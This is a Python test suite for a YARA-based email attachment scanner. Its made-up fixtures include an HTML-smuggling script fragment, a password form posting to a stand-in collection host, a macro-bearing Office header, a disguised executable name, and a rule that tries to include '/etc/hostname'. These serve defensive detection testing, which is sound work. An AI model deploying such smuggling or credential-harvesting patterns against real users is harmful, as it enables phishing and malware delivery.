"""The YARA check. Every sample is made up."""
import base64
import ctypes
import io
import os
import sys
import tempfile
import time
import zipfile
from pathlib import Path
from unittest import mock

import yara
from django.test import TestCase, override_settings

from workflows.checks import CHECKS, DONE, FAILED, NOTHING, SKIPPED
from workflows.material import from_bytes
from workflows.yara_scan import load, scan

from . import mails

SMUGGLING = """<html><script>var b = atob(data); var f = new Blob([b]);
a.href = URL.createObjectURL(f); a.download = "invoice.iso"; a.click();</script></html>"""
FORM = '<form method="post" action="https://collect.example.com/p"><input type="password" name="p"></form>'
MACRO = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 64 + b"_VBA_PROJECT\0AutoOpen\0"
PROGRAM = b"MZ" + b"\0" * 64
libc = ctypes.CDLL(None)
MARKER = 'rule marker { meta: points = 7 strings: $a = "zebra-marker" condition: $a }'


def mail(*files, body="hello"):
    msg = mails._message(body=body)
    for name, data in files:
        msg.add_attachment(data, maintype="application", subtype="octet-stream", filename=name)
    return msg.as_bytes()


def zipped(name, data):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        z.writestr(name, data)
    return out.getvalue()


class YaraTests(TestCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.folder = Path(folder.name)
        override = override_settings(YARA_RULES_DIR=folder.name)
        override.enable()
        self.addCleanup(override.disable)

    def rule(self, name, text):
        (self.folder / name).write_text(text)

    def run_check(self, raw, shipped=True):
        with mails.ours(), mock.patch("workflows.yara_scan.shipped_on", return_value=shipped):
            return CHECKS["base.yara"].run(from_bytes(raw))

    def matched(self, results):
        return {(r.item.label, r.detail): r.outputs["points"] for r in results if r.status == DONE and r.outputs["matches"]}

    def test_each_shipped_rule_matches_its_sample(self):
        for name, data, rule in (("page.html", SMUGGLING.encode(), "html_smuggling"),
                                 ("page.html", FORM.encode(), "password_form"),
                                 ("old.doc", MACRO, "office_auto_macro"),
                                 ("invoice.pdf.exe", PROGRAM, "program_named_as_document")):
            found = self.matched(self.run_check(mail((name, data))))
            self.assertEqual([detail for label, detail in found if label == "attachment 1"], [f"shipped/{rule}"], rule)

    def test_ordinary_files_match_nothing(self):
        results = self.run_check(mail(("report.pdf", b"%PDF-1.4 text"), ("setup.exe", PROGRAM),
                                      ("a.html", b'<form action="/search"><input type="password"></form>'),
                                      ("b.doc", MACRO.replace(b"AutoOpen", b"Module1x"))))
        self.assertEqual(self.matched(results), {})
        self.assertEqual({r.status for r in results}, {DONE})

    def test_a_folder_rule_with_its_points_on_a_body_and_inside_an_archive(self):
        self.rule("mine.yar", MARKER)
        results = self.run_check(mail(("a.zip", zipped("in.txt", "zebra-marker")), body="a zebra-marker here"))
        self.assertEqual(self.matched(results), {("attachment 1", "folder/mine.yar/marker"): 7, ("text body", "folder/mine.yar/marker"): 7})
        self.assertNotIn("zebra-marker", repr([(r.detail, r.outputs, r.facts) for r in results]))

    def test_default_and_bounded_points(self):
        self.rule("mine.yar", 'rule plain { condition: true } rule big { meta: points = 99 condition: true }')
        [result] = [r for r in self.run_check(mail(), shipped=False) if r.status == DONE]
        self.assertEqual({f.points for f in result.facts}, {4, 15})

    def test_a_broken_file_is_failed_and_the_others_still_load(self):
        self.rule("bad.yar", "rule broken {")
        self.rule("inc.yar", 'include "/etc/hostname"')
        self.rule("mine.yar", MARKER)
        results = self.run_check(mail(body="zebra-marker"))
        self.assertIn(("text body", "folder/mine.yar/marker"), self.matched(results))
        [failed] = [r for r in results if r.status == FAILED]
        self.assertIn("bad.yar", failed.detail)
        self.assertIn("inc.yar", failed.detail)

    def test_a_cortex_index_file_is_passed_over(self):
        self.rule("index.yar", '// all\ninclude "./mine.yar"\n')
        self.rule("mine.yar", MARKER)
        sources, broken = load()
        self.assertEqual((broken, len([s for s, _ in sources if s != "shipped"])), ([], 1))

    def test_a_changed_file_is_read_again(self):
        self.rule("mine.yar", MARKER)
        self.assertTrue(self.matched(self.run_check(mail(body="zebra-marker"), shipped=False)))
        self.rule("mine.yar", MARKER.replace("zebra-marker", "other-word-here"))
        os.utime(self.folder / "mine.yar", ns=(1, 1))
        self.assertFalse(self.matched(self.run_check(mail(body="zebra-marker"), shipped=False)))

    def test_no_rules_is_skipped_and_an_empty_mail_is_nothing(self):
        self.assertEqual([r.status for r in self.run_check(mail(), shipped=False)], [SKIPPED])
        self.assertEqual([r.status for r in self.run_check(mails._message(body="").as_bytes())], [NOTHING])

    def test_timeout_large_file_and_shut_archive_are_failed(self):
        self.rule("mine.yar", MARKER)
        with mock.patch("workflows.yara_scan.match", side_effect=yara.TimeoutError("zebra")):
            results = self.run_check(mail(body="hello"))
        self.assertEqual({r.status for r in results}, {FAILED})
        big = self.run_check(mail(("big.bin", b"a" * (10 * 1024 * 1024 + 1))))
        self.assertIn(("attachment 1", FAILED), [(r.item.label, r.status) for r in big if r.item])
        shut = self.run_check(mail(("x.7z", b"7z\xbc\xaf\x27\x1c" + b"\0" * 32)))
        self.assertIn(("attachment 1", FAILED), [(r.item.label, r.status) for r in shut if r.item])

    def test_a_console_rule_logs_nothing(self):
        self.rule("mine.yar", 'import "console" rule talk { strings: $a = "zebra" condition: $a and console.log("zebra") }')
        with tempfile.TemporaryFile() as out:
            kept = os.dup(1)
            sys.stdout.flush()
            os.dup2(out.fileno(), 1)  # the module writes past Python's own print
            try:
                self.run_check(mail(body="zebra"), shipped=False)
                sys.stdout.flush()
                libc.fflush(None)
            finally:
                os.dup2(kept, 1)
                os.close(kept)
            out.seek(0)
            self.assertNotIn(b"zebra", out.read())

    def test_a_form_flood_costs_little(self):
        began = time.monotonic()
        results = self.run_check(mail(("a.html", b"<form " * 1_500_000), body="hello"))
        self.assertNotIn(FAILED, [r.status for r in results])
        self.assertLess(time.monotonic() - began, 4)

    def test_a_script_library_is_not_smuggling(self):
        library = "var b = new Blob([atob(x)]); var u = URL.createObjectURL(b); new Worker(u);"
        self.assertEqual(self.matched(self.run_check(mail(("lib.js", library.encode())))), {})

    def test_easy_name_tricks_and_protocol_relative_forms_match(self):
        for name, data in (("invoice.pdf .exe", PROGRAM), ("invoice.pdf.exe.", PROGRAM),
                           ("a.html", FORM.replace("https:", "").encode())):
            self.assertTrue(self.matched(self.run_check(mail((name, data)))), name)

    def test_the_match_limit_is_failed(self):
        self.rule("mine.yar", 'rule tail { strings: $a = "ab" condition: $a at filesize - 2 }')
        results = self.run_check(mail(("big.bin", b"ab" * 1_100_000)), shipped=False)
        self.assertIn(("attachment 1", FAILED), [(r.item.label, r.status) for r in results if r.item])

    def test_a_match_found_stays_when_a_later_scan_fails(self):
        self.rule("a.yar", MARKER)
        self.rule("b.yar", "rule other { condition: false }")
        real = __import__("workflows.yara_scan", fromlist=["match"]).match

        def second_times_out(rules, *args):
            if any(r.identifier == "other" for r in rules):
                raise yara.TimeoutError("late")
            return real(rules, *args)

        with mock.patch("workflows.yara_scan.match", second_times_out):
            results = self.run_check(mail(body="zebra-marker"), shipped=False)
        self.assertIn(("text body", "folder/a.yar/marker"), self.matched(results))
        self.assertIn(FAILED, [r.status for r in results])

    def test_a_name_with_broken_bytes_is_still_scanned(self):
        self.rule("mine.yar", MARKER)
        self.assertEqual(list(scan(load()[0], b"zebra-marker", "a\udcff.txt", time.monotonic() + 5, found := {}) or found),
                         ["folder/mine.yar/marker"])

    def test_parts_that_are_no_attachment_and_no_body_are_scanned(self):
        self.rule("mine.yar", MARKER)
        nameless = (b"From: a@b.example\nMIME-Version: 1.0\nContent-Type: multipart/mixed; boundary=X\n\n--X\n"
                    b"Content-Type: text/plain\n\nhi\n--X\nContent-Type: application/x-msdownload\n\nzebra-marker\n--X--\n")
        inner = mails._message(body="a zebra-marker inside")
        outer = mails._message(body="see the mail")
        outer.add_attachment(inner)
        for raw in (nameless, outer.as_bytes()):
            self.assertTrue(self.matched(self.run_check(raw, shipped=False)))

    def test_an_include_file_of_any_name_and_a_missing_target(self):
        self.rule("mine.yar", MARKER)
        self.rule("malware_index.yar", 'include "./mine.yar"\n')
        self.assertEqual(load()[1], [])
        self.rule("index.yar", 'include "./x.rule"\n')
        self.rule("x.rule", MARKER)
        self.assertEqual(len(load()[1]), 1)

    def test_a_missing_folder_and_a_file_not_in_utf8_are_said(self):
        (self.folder / "latin.yar").write_bytes(b'rule l { strings: $a = "caf\xe9" condition: $a }')
        self.assertEqual(load()[1], ["folder/latin.yar"])
        with override_settings(YARA_RULES_DIR=str(self.folder / "gone")):
            self.assertEqual(len(load()[1]), 1)

    def test_one_rule_name_in_two_files_stays_two(self):
        self.rule("a.yar", "rule d { meta: points = 9 condition: true }")
        self.rule("b.yar", "rule d { meta: points = 1 condition: true }")
        [result] = [r for r in self.run_check(mail(), shipped=False) if r.status == DONE]
        self.assertEqual((result.outputs["matches"], result.outputs["points"]), (2, 10))

    def test_attachments_are_numbered_as_the_other_checks_number_them(self):
        self.rule("mine.yar", MARKER)
        results = self.run_check(mail(("big.bin", b"a" * (25 * 1024 * 1024 + 1)), ("b.txt", b"zebra-marker")), shipped=False)
        self.assertIn(("attachment 1", "folder/mine.yar/marker"), self.matched(results))

    def raw_part(self, content_type, body, extra=b""):
        return (b"From: a@b.example\nMIME-Version: 1.0\nContent-Type: multipart/mixed; boundary=X\n\n--X\n"
                b"Content-Type: text/plain\n\nhi\n--X\nContent-Type: " + content_type + b"\n" + extra + b"\n" + body + b"\n--X--\n")

    def test_nameless_parts_of_any_type_and_nameless_archives_are_scanned(self):
        self.rule("mine.yar", MARKER)
        for content_type in (b"text/calendar", b"text/xml", b"text/rtf"):
            self.assertTrue(self.matched(self.run_check(self.raw_part(content_type, b"zebra-marker"), shipped=False)),
                            content_type)
        archive = base64.b64encode(zipped("in.txt", "zebra-marker"))
        raw = self.raw_part(b"application/zip", archive, b"Content-Transfer-Encoding: base64\n")
        self.assertTrue(self.matched(self.run_check(raw, shipped=False)))
        shut = base64.b64encode(b"7z\xbc\xaf\x27\x1c" + b"\0" * 32)
        raw = self.raw_part(b"application/x-7z-compressed", shut, b"Content-Transfer-Encoding: base64\n")
        self.assertIn(FAILED, [r.status for r in self.run_check(raw, shipped=False)])

    def test_an_encoded_attached_mail_is_failed(self):
        self.rule("mine.yar", MARKER)
        inner = base64.b64encode(b"Subject: x\n\nzebra-marker\n")
        raw = self.raw_part(b"message/rfc822", inner, b"Content-Transfer-Encoding: base64\n")
        self.assertIn(FAILED, [r.status for r in self.run_check(raw, shipped=False)])

    def test_many_other_parts_are_one_result(self):
        self.rule("mine.yar", MARKER)
        part = b"--X\nContent-Type: application/octet-stream\n\nq\n"
        raw = (b"From: a@b.example\nMIME-Version: 1.0\nContent-Type: multipart/mixed; boundary=X\n\n" + part * 300 + b"--X--\n")
        self.assertLess(len(self.run_check(raw, shipped=False)), 60)

    def test_a_configmap_folder_counts_once_and_a_linked_folder_is_said(self):
        data = self.folder / "..2026_12_25"
        data.mkdir()
        (data / "mine.yar").write_text(MARKER)
        (self.folder / "..data").symlink_to(data.name)
        (self.folder / "mine.yar").symlink_to("..data/mine.yar")
        sources, broken = load()
        self.assertEqual(([s for s, _ in sources if s != "shipped"], broken), (["folder/mine.yar"], []))
        elsewhere = tempfile.TemporaryDirectory()
        self.addCleanup(elsewhere.cleanup)
        (self.folder / "linked").symlink_to(elsewhere.name)
        self.assertEqual(len(load()[1]), 1)
